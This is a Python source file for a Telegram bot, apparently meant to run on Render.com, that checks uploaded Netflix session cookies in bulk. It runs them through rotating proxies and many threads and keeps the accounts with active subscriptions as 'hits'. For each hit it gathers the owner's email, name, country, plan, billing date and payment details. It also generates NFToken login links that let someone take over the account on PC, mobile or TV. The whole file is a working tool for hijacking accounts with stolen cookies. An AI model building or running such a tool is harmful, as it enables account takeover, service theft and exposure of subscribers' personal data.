            "localizedPlanName": extract_first_match(response_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
            "planPrice": extract_first_match(response_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"']),
            "paymentMethodType": extract_first_match(response_text, [r'"paymentMethodType"\s*:\s*"([^"]+)"', r'"paymentMethod"\s*:\s*"([^"]+)"']),
            "maskedCard": extract_first_match(response_text, [r'"maskedCard"\s*:\s*"([^"]+)"', r'"paymentMethodLast4"\s*:\s*"([^"]+)"']),
            "phoneNumber": extract_first_match(response_text, [r'"phoneNumber"\s*:\s*"([^"]+)"']),
            "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
            "holdStatus": extract_bool_value(response_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)']),
            "emailVerified": extract_bool_value(response_text, [r'"emailVerified"\s*:\s*(true|false)']),
            "profiles": extract_profile_names(response_text),
        }
        extracted = merge_info(graphql_info, extracted)
    profiles = extracted.get("profiles")
    if profiles:
        extracted["profileCount"] = len([n for n in profiles.split(", ") if n])
        extracted["profilesDisplay"] = profiles
    else:
        extracted["profileCount"] = None
        extracted["profilesDisplay"] = None
    return extracted

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = "".join(ch for ch in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan) if raw_plan else ""
    if "premium" in norm or "4k" in norm or "uhd" in norm:
        return "premium", "Premium"
    if "standard" in norm and "ad" in norm:
        return "standard_with_ads", "Standard With Ads"
    if "standard" in norm:
        return "standard", "Standard"
    if "basic" in norm:
        return "basic", "Basic"
    if "mobile" in norm:
        return "mobile", "Mobile"
    return (norm or "unknown"), (raw_plan or "Unknown")

def is_subscribed_account(info):
    status = normalize_plan_key((info or {}).get("membershipStatus"))
    return status == "current_member"

def is_on_hold_account(info):
    hold_value = format_boolean_label((info or {}).get("holdStatus"))
    if hold_value is not None:
        return hold_value == "Yes"
    status = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(t in status for t in ("hold", "past_due", "payment_retry", "paused", "suspend"))

def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "Missing required cookies for NFToken"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    for _ in range(max(1, int(attempts or 1))):
        try:
            response = requests.get(
                NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False
            )
            if response.status_code != 200:
                continue
            data = response.json()
            token_data = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            expires = token_data.get("expires")
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(expires)}, None
        except Exception:
            continue
    return None, "NFToken API error"

def get_nftoken_mode(config):
    raw_mode = str((config or {}).get("nftoken", "both")).strip().lower()
    return raw_mode if raw_mode in {"false", "pc", "mobile", "both"} else "both"

def get_add_emojis_mode(config):
    raw_mode = str((config or {}).get("add_emojis", "webhook")).strip().lower()
    return raw_mode if raw_mode in {"false", "txt", "webhook", "both"} else "webhook"

def get_nftoken_expiry_utc(expires=None):
    if isinstance(expires, (int, float)):
        ts = int(expires)
        if len(str(abs(ts))) == 13:
            ts //= 1000
        return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return unknown_fallback
    if cleaned.strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return cleaned

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned[:19], fmt[:19])
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        return None

def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned

def format_member_since(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %Y") if parsed else cleaned

def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    if len(raw) == 2 and raw.isalpha():
        return "".join(chr(127397 + ord(ch)) for ch in raw)
    return ""

def build_account_detail_lines(config, info, is_subscribed, use_emojis=False, include_country_flag=True):
    txt_fields = (config or {}).get("txt_fields", {})
    _, plan_label = derive_plan_info(info, is_subscribed)
    country = normalize_output_value(info.get("countryOfSignup"))
    country_disp = f"{country} {country_code_to_flag(country)}".strip() if include_country_flag else country
    mapping = [
        ("name", "Name", normalize_output_value(info.get("accountOwnerName"))),
        ("email", "Email", normalize_output_value(info.get("email"))),
        ("country", "Country", country_disp),
        ("plan", "Plan", plan_label),
        ("member_since", "Member Since", format_member_since(info.get("memberSince"))),
        ("next_billing", "Next Billing", format_display_date(info.get("nextBillingDate"))),
        ("payment_method", "Payment", normalize_output_value(info.get("paymentMethodType"), na_when_false=True)),
        ("card", "Card", normalize_output_value(info.get("maskedCard"), unknown_fallback="N/A", na_when_false=True)),
        ("phone", "Phone", normalize_output_value(info.get("phoneNumber"), unknown_fallback="N/A")),
        ("quality", "Quality", normalize_output_value(info.get("videoQuality"))),
        ("max_streams", "Streams", normalize_output_value(info.get("maxStreams"))),
        ("plan_price", "Price", normalize_output_value(info.get("planPrice"), unknown_fallback="N/A")),
        ("hold_status", "Hold Status", normalize_output_value(info.get("holdStatus"), unknown_fallback="No")),
        ("extra_members", "Extra Member", "No"),
        ("email_verified", "Email Verified", normalize_output_value(info.get("emailVerified"), unknown_fallback="No")),
        ("membership_status", "Membership Status", normalize_output_value(info.get("membershipStatus"))),
        ("profiles", "Profiles", normalize_output_value(info.get("profilesDisplay"), unknown_fallback="None")),
        ("user_guid", "User GUID", normalize_output_value(info.get("userGuid"))),
    ]
    lines = []
    for key, label, val in mapping:
        if txt_fields.get(key, True):
            lines.append(f"{label}: {val}")
    return lines

def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def is_active_subscription(info):
    next_billing = info.get("nextBillingDate")
    if not next_billing:
        return False
    parsed = parse_localized_date(next_billing)
    return parsed.date() > datetime.now().date() if parsed else False

def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    response = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if response.status_code == 200 and response.text:
        return response.text, response.status_code, extract_info(response.text)
    return response.text, response.status_code, None

def render_fancy_dashboard(counts, plan_counts, plan_labels, cookies_left, cookies_total, colored=True, start_time=None, last_hit_info=None, num_threads=30):
    border_color = "\033[90m"
    processed = cookies_total - cookies_left
    percent = (processed / cookies_total) * 100 if cookies_total else 0
    bar = "█" * int(50 * percent / 100) + "░" * (50 - int(50 * percent / 100))
    bad_str = f"BAD ACCOUNTS  : {counts.get('bad', 0):,}"
    err_str = f"ERRORS        : {counts.get('errors', 0):,}"
    unk_str = f"UNKNOWN       : {counts.get('unknown', 0):,}"
    clear_screen()
    print(color_text(f"Progress: [{bar}] {percent:.0f}% ({processed}/{cookies_total})", border_color, colored))
    print(f"{bad_str} | {err_str} | {unk_str}")

def get_cookie_tasks_from_source(source_path):
    tasks = []
    if os.path.isfile(source_path):
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                bundles = extract_netflix_cookie_bundles(f.read())
            for b in bundles:
                tasks.append({
                    "kind": "bundle",
                    "cookie_file": os.path.basename(source_path),
                    "cookie_path": source_path,
                    "bundle": b,
                    "bundle_label": build_bundle_display_name(os.path.basename(source_path), b.get("index", 1), len(bundles)),
                })
        except Exception:
            pass
    elif os.path.isdir(source_path):
        for root, _, files in os.walk(source_path):
            for fname in sorted(files):
                if not fname.lower().endswith((".txt", ".json")):
                    continue
                path = os.path.join(root, fname)
                try:
                    with open(path, "r", encoding="utf-8", errors="ignore") as f:
                        bundles = extract_netflix_cookie_bundles(f.read())
                    for b in bundles:
                        tasks.append({
                            "kind": "bundle",
                            "cookie_file": fname,
                            "cookie_path": path,
                            "bundle": b,
                            "bundle_label": build_bundle_display_name(fname, b.get("index", 1), len(bundles)),
                        })
                except Exception:
                    continue
    return tasks

# ----------------------------------------------------------------------
# Render.com Telegram Bot (ENV: BOT_TOKEN, ADMIN_IDS, RENDER_THREADS)
# ----------------------------------------------------------------------
USER_SETUP_CONFIG = {
    "txt_fields": {
        "name": True, "email": True, "max_streams": True, "plan_price": True,
        "plan": True, "country": True, "member_since": True, "next_billing": True,
        "extra_members": True, "payment_method": True, "card": False, "phone": False,
        "quality": True, "hold_status": True, "email_verified": False,
        "membership_status": True, "profiles": True, "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {"telegram": {"enabled": False, "bot_token": "", "chat_id": "", "mode": "full", "plans": "premium"}},
    "display": {"mode": "full"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {"request_timeout_seconds": 15, "fallback_account_page": False, "retry_incomplete_info": False, "nftoken_for_free": False},
}

BOT_CACHE = {}
BOT_CACHE_LOCK = threading.Lock()
BOT_CACHE_FILE = os.path.join("Results", "bot_hits_cache.json")

def get_admin_ids():
    raw = (os.environ.get("ADMIN_IDS") or "").strip()
    if not raw:
        return set()
    ids = set()
    for part in re.split(r"[,\s;]+", raw):
        part = part.strip()
        if part.isdigit():
            ids.add(int(part))
    return ids

def is_admin(user_id):
    admins = get_admin_ids()
    return True if not admins else (user_id in admins)

def load_bot_cache():
    global BOT_CACHE
    try:
        if os.path.exists(BOT_CACHE_FILE):
            with open(BOT_CACHE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, dict):
                with BOT_CACHE_LOCK:
                    BOT_CACHE = data
    except Exception:
        pass

def save_bot_cache():
    try:
        os.makedirs(os.path.dirname(BOT_CACHE_FILE), exist_ok=True)
        with BOT_CACHE_LOCK:
            snapshot = copy.deepcopy(BOT_CACHE)
        with open(BOT_CACHE_FILE, "w", encoding="utf-8") as f:
            json.dump(snapshot, f, ensure_ascii=False)
    except Exception:
        pass

def clear_old_bot_cache():
    with BOT_CACHE_LOCK:
        BOT_CACHE.clear()
    try:
        if os.path.exists(BOT_CACHE_FILE):
            os.remove(BOT_CACHE_FILE)
    except Exception:
        pass

def tg_api(token, method, payload=None, files=None, timeout=35):
    url = f"https://api.telegram.org/bot{token}/{method}"
    try:
        if files:
            r = requests.post(url, data=payload or {}, files=files, timeout=timeout)
        else:
            r = requests.post(url, json=payload or {}, timeout=timeout)
        return r.json()
    except Exception:
        return {"ok": False}

def tg_edit_message(token, chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    tg_api(token, "editMessageText", payload)

def register_bot_commands(token):
    tg_api(token, "setMyCommands", {
        "commands": [
            {"command": "start", "description": "Welcome menu & clear old cache"},
            {"command": "hits", "description": "Browse cached active hits"},
            {"command": "clearcache", "description": "Remove old bot hit cache (Admin)"},
        ]
    })

def build_welcome_message():
    return (
        "<b>🎬 Netflix Hit Checker Bot</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "• Send a <b>.txt</b> or <b>.zip</b> cookie file to check account-by-account.\n"
        "• Skips <b>Free</b>, <b>Duplicate</b>, and <b>Expired</b> accounts.\n"
        "• Stores &amp; shows <b>Active Subscribed Hits</b> only.\n"
        "• Select any hit for details + <b>TV / PC / Mobile</b> NFToken login."
    )

def build_welcome_keyboard():
    return {
        "inline_keyboard": [
            [
                {"text": "📦 Active Hits", "callback_data": "menu:hits:0"},
                {"text": "🗑️ Clear Cache", "callback_data": "menu:clear"},
            ],
            [
                {"text": "⚙️ Config", "callback_data": "menu:config"},
                {"text": "🔄 Refresh", "callback_data": "menu:home"},
            ],
        ]
    }

def build_hits_selector_keyboard(hit_ids, page=0, page_size=6):
    total = len(hit_ids)
    start = page * page_size
    chunk = hit_ids[start:start + page_size]
    rows = []
    with BOT_CACHE_LOCK:
        for hid in chunk:
            info = (BOT_CACHE.get(hid) or {}).get("info", {})
            email = info.get("email") or "unknown"
            country = info.get("countryOfSignup") or "??"
            _, plan_label = derive_plan_info(info, True)
            rows.append([{"text": f"{country} | {plan_label} | {email[:22]}", "callback_data": f"hit:{hid}"}])
    nav = []
    if page > 0:
        nav.append({"text": "⬅️ Prev", "callback_data": f"menu:hits:{page - 1}"})
    if start + page_size < total:
        nav.append({"text": "Next ➡️", "callback_data": f"menu:hits:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Home", "callback_data": "menu:home"}])
    return {"inline_keyboard": rows}

def build_hit_detail_view(item):
    info = item.get("info", {})
    cfg = merge_config(DEFAULT_CONFIG, USER_SETUP_CONFIG)
    _, plan_label = derive_plan_info(info, True)
    lines = [_escape_html(x) for x in build_account_detail_lines(cfg, info, True, use_emojis=True, include_country_flag=True)]
    nft_data = item.get("nftoken") or {}
    token = nft_data.get("token")
    buttons = []
    if token:
        buttons.append([
            {"text": "📱 Mobile Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
            {"text": "🖥️ PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"},
        ])
        buttons.append([{"text": "📺 TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}])
        nft_block = (
            f"\n<b>🔑 NFToken:</b> <code>{_escape_html(token)}</code>\n"
            f"<b>⏳ Valid Till (UTC):</b> <code>{_escape_html(nft_data.get('expires_at_utc') or 'N/A')}</code>"
        )
    else:
        nft_block = "\n<b>🔑 NFToken:</b> <code>Unavailable</code>"
    buttons.append([
        {"text": "⬅️ Back to Hits", "callback_data": "menu:hits:0"},
        {"text": "🏠 Home", "callback_data": "menu:home"},
    ])
    return f"<b>✨ {_escape_html(plan_label.upper())} HIT DETAILS</b>\n━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + nft_block, {"inline_keyboard": buttons}

def check_cookies_for_telegram(cookie_source, bot_token, chat_id, status_msg_id, num_threads=12):
    config = merge_config(DEFAULT_CONFIG, USER_SETUP_CONFIG)
    create_base_folders()
    cleanup_stale_temp_files()
    tasks = get_cookie_tasks_from_source(cookie_source)
    total = len(tasks)
    if total == 0:
        tg_edit_message(bot_token, chat_id, status_msg_id, "❌ No valid Netflix cookies found in the uploaded file.")
        return

    task_queue = queue.Queue()
    for t in tasks:
        task_queue.put(t)

    counts = {"hits": 0, "skipped_free": 0, "skipped_expired": 0, "skipped_dup": 0, "bad": 0, "errors": 0}
    done_count = [0]
    seen_emails = set()
    seen_lock = threading.Lock()
    stats_lock = threading.Lock()
    stop_event = threading.Event()
    start_time = time.time()
    new_hit_ids = []
    proxies = load_proxies()
    retries_cfg = config.get("retries", {})
    perf_cfg = config.get("performance", {})
    max_attempts = max(1, int(retries_cfg.get("error_proxy_attempts", 3)))
    nft_attempts = max(1, int(retries_cfg.get("nftoken_attempts", 1)))
    timeout_sec = max(5, int(perf_cfg.get("request_timeout_seconds", 15)))
    fallback_page = bool(perf_cfg.get("fallback_account_page", False))
    retryable_codes = {403, 429, 500, 502, 503, 504}

    def pick_proxy(used):
        if not proxies:
            return None, None
        avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(avail)
        return proxies[idx], idx

    def render_progress():
        with stats_lock:
            done = done_count[0]
            elapsed = max(0.001, time.time() - start_time)
            cpm = int((done / elapsed) * 60) if done > 0 else 0
            pct = int((done / total) * 100)
            filled = int(14 * pct / 100)
            bar = "█" * filled + "░" * (14 - filled)
            skipped = counts["skipped_free"] + counts["skipped_expired"] + counts["skipped_dup"]
            bad_err = counts["bad"] + counts["errors"]
            text = (
                f"<b>⏳ Checking Accounts...</b>\n"
                f"<code>[{bar}] {pct}%</code> ({done}/{total})\n"
                f"<b>⚡ CPM:</b> <code>{cpm}</code> | <b>🧵 Threads:</b> <code>{num_threads}</code>\n"
                f"<b>✅ Active Hits:</b> <code>{counts['hits']}</code> | "
                f"<b>⏭️ Skipped:</b> <code>{skipped}</code> | "
                f"<b>❌ Bad/Err:</b> <code>{bad_err}</code>"
            )
        tg_edit_message(bot_token, chat_id, status_msg_id, text)

    def worker():
        while not stop_event.is_set():
            try:
                task = task_queue.get_nowait()
            except queue.Empty:
                break
            bundle = task.get("bundle") or {}
            netscape_content = bundle.get("netscape_text", "")
            cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
            if not cookies or not has_required_netflix_cookies(cookies):
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1
                continue
            session = requests.Session()
            session.cookies.update(cookies)
            used_proxies = set()
            response_text = None
            status_code = None
            extracted_info = None
            last_exc = None
            for attempt in range(max_attempts):
                proxy, p_idx = pick_proxy(used_proxies)
                if p_idx is not None:
                    used_proxies.add(p_idx)
                try:
                    response_text, status_code, extracted_info = get_account_page(
                        session, proxy, request_timeout=timeout_sec, fallback_account_page=fallback_page
                    )
                    if status_code == 200 and response_text:
                        break
                    if status_code in retryable_codes and attempt < max_attempts - 1:
                        continue
                    break
                except Exception as exc:
                    last_exc = exc
            if status_code == 200 and response_text:
                info = extracted_info or extract_info(response_text)
                email_key = (decode_netflix_value(info.get("email")) or "").strip().lower()
                if not is_subscribed_account(info):
                    with stats_lock:
                        counts["skipped_free"] += 1
                        done_count[0] += 1
                    continue
                if not is_active_subscription(info):
                    with stats_lock:
                        counts["skipped_expired"] += 1
                        done_count[0] += 1
                    continue
                if email_key:
                    with seen_lock:
                        if email_key in seen_emails:
                            with stats_lock:
                                counts["skipped_dup"] += 1
                                done_count[0] += 1
                            continue
                        seen_emails.add(email_key)
                nft_data, _ = create_nftoken(cookies, nft_attempts)
                hit_id = uuid.uuid4().hex[:10]
                with BOT_CACHE_LOCK:
                    BOT_CACHE[hit_id] = {
                        "id": hit_id,
                        "info": info,
                        "cookie": netscape_content,
                        "nftoken": nft_data,
                        "created_at": datetime.now(timezone.utc).isoformat(),
                    }
                with stats_lock:
                    counts["hits"] += 1
                    new_hit_ids.append(hit_id)
                    done_count[0] += 1
            elif last_exc is not None or status_code in retryable_codes:
                with stats_lock:
                    counts["errors"] += 1
                    done_count[0] += 1
            else:
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1

    def animator():
        while not stop_event.is_set():
            render_progress()
            time.sleep(2.5)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    anim_t = threading.Thread(target=animator, daemon=True)
    for t in threads:
        t.start()
    anim_t.start()
    for t in threads:
        t.join()
    stop_event.set()
    anim_t.join(timeout=1)
    save_bot_cache()

    summary = (
        f"<b>✅ Check Complete</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"• Total Checked: <code>{total}</code>\n"
        f"• Active Hits Stored: <code>{counts['hits']}</code>\n"
        f"• Skipped (Free): <code>{counts['skipped_free']}</code>\n"
        f"• Skipped (Expired): <code>{counts['skipped_expired']}</code>\n"
        f"• Skipped (Duplicate): <code>{counts['skipped_dup']}</code>\n"
        f"• Bad / Errors: <code>{counts['bad'] + counts['errors']}</code>"
    )
    if new_hit_ids:
        tg_edit_message(bot_token, chat_id, status_msg_id, summary + "\n\nSelect a hit below:", reply_markup=build_hits_selector_keyboard(new_hit_ids, 0))
    else:
        tg_edit_message(bot_token, chat_id, status_msg_id, summary, reply_markup=build_welcome_keyboard())

def handle_document(token, message):
    chat_id = message["chat"]["id"]
    doc = message.get("document") or {}
    file_name = doc.get("file_name") or "upload.txt"
    file_id = doc.get("file_id")
    lower = file_name.lower()
    if not (lower.endswith(".txt") or lower.endswith(".zip")):
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "Please send a .txt or .zip file."})
        return
    info_res = tg_api(token, "getFile", {"file_id": file_id})
    file_path = (info_res.get("result") or {}).get("file_path")
    if not file_path:
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "❌ Failed to fetch file from Telegram."})
        return
    work_dir = os.path.join("work", uuid.uuid4().hex[:10])
    os.makedirs(work_dir, exist_ok=True)
    local_file = os.path.join(work_dir, os.path.basename(file_name))
    try:
        dl = requests.get(f"https://api.telegram.org/file/bot{token}/{file_path}", timeout=60)
        with open(local_file, "wb") as f:
            f.write(dl.content)
        source_path = local_file
        if lower.endswith(".zip"):
            extract_dir = os.path.join(work_dir, "extracted")
            os.makedirs(extract_dir, exist_ok=True)
            with zipfile.ZipFile(local_file, "r") as zf:
                zf.extractall(extract_dir)
            source_path = extract_dir
        status_res = tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⏳ Preparing account check...", "parse_mode": "HTML"})
        status_msg_id = (status_res.get("result") or {}).get("message_id")
        threads = max(4, min(32, int(os.environ.get("RENDER_THREADS", "12"))))
        threading.Thread(target=check_cookies_for_telegram, args=(source_path, token, chat_id, status_msg_id, threads), daemon=True).start()
    except Exception as exc:
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": f"❌ Error: {_escape_html(exc)}", "parse_mode": "HTML"})

def handle_callback(token, cq):
    cq_id = cq["id"]
    user_id = (cq.get("from") or {}).get("id")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    msg_id = msg.get("message_id")
    data = cq.get("data") or ""
    tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id})

    if data == "menu:home":
        tg_edit_message(token, chat_id, msg_id, build_welcome_message(), reply_markup=build_welcome_keyboard())
    elif data == "menu:clear":
        if not is_admin(user_id):
            tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id, "text": "Admin only.", "show_alert": True})
            return
        clear_old_bot_cache()
        tg_edit_message(token, chat_id, msg_id, "🗑️ Old bot hit cache cleared.", reply_markup=build_welcome_keyboard())
    elif data == "menu:config":
        if not is_admin(user_id):
            tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id, "text": "Admin only.", "show_alert": True})
            return
        cfg_preview = json.dumps(USER_SETUP_CONFIG, indent=2)
        tg_edit_message(token, chat_id, msg_id, f"<b>⚙️ Active Config</b>\n<pre>{_escape_html(cfg_preview[:3500])}</pre>", reply_markup=build_welcome_keyboard())
    elif data.startswith("menu:hits:"):
        page = int(data.split(":")[-1] or 0)
        with BOT_CACHE_LOCK:
            hit_ids = list(BOT_CACHE.keys())
        if not hit_ids:
            tg_edit_message(token, chat_id, msg_id, "No active hits cached yet.", reply_markup=build_welcome_keyboard())
            return
        tg_edit_message(token, chat_id, msg_id, f"<b>📦 Active Hits ({len(hit_ids)})</b>\nSelect an account:", reply_markup=build_hits_selector_keyboard(hit_ids, page=page))
    elif data.startswith("hit:"):
        hid = data.split(":", 1)[1]
        with BOT_CACHE_LOCK:
            item = BOT_CACHE.get(hid)
        if not item:
            tg_edit_message(token, chat_id, msg_id, "Hit not found in cache.", reply_markup=build_welcome_keyboard())
            return
        text, kb = build_hit_detail_view(item)
        tg_edit_message(token, chat_id, msg_id, text, reply_markup=kb)

def run_telegram_bot(token):
    clear_old_bot_cache()
    load_bot_cache()
    register_bot_commands(token)
    offset = 0
    print("Telegram bot started (Render worker mode).")
    while True:
        res = tg_api(token, "getUpdates", {"offset": offset, "timeout": 30})
        if not res.get("ok"):
            time.sleep(3)
            continue
        for upd in res.get("result") or []:
            offset = upd["update_id"] + 1
            if "message" in upd:
                msg = upd["message"]
                text = (msg.get("text") or "").strip()
                chat_id = msg["chat"]["id"]
                user_id = (msg.get("from") or {}).get("id")
                if text.startswith("/start"):
                    clear_old_bot_cache()
                    tg_api(token, "sendMessage", {
                        "chat_id": chat_id,
                        "text": build_welcome_message(),
                        "parse_mode": "HTML",
                        "reply_markup": build_welcome_keyboard(),
                    })
                elif text.startswith("/clearcache"):
                    if not is_admin(user_id):
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⛔ Admin only."})
                        continue
                    clear_old_bot_cache()
                    tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "🗑️ Old bot hit cache removed."})
                elif text.startswith("/hits"):
                    with BOT_CACHE_LOCK:
                        hit_ids = list(BOT_CACHE.keys())
                    if not hit_ids:
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "No active hits cached yet."})
                    else:
                        tg_api(token, "sendMessage", {
                            "chat_id": chat_id,
                            "text": f"<b>📦 Active Hits ({len(hit_ids)})</b>",
                            "parse_mode": "HTML",
                            "reply_markup": build_hits_selector_keyboard(hit_ids, 0),
                        })
                elif "document" in msg:
                    handle_document(token, msg)
            elif "callback_query" in upd:
                handle_callback(token, upd["callback_query"])

def main():
    env_token = (os.environ.get("BOT_TOKEN") or "").strip()
    if env_token:
        run_telegram_bot(env_token)
        return
    print("BOT_TOKEN environment variable is not set.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped by user.")
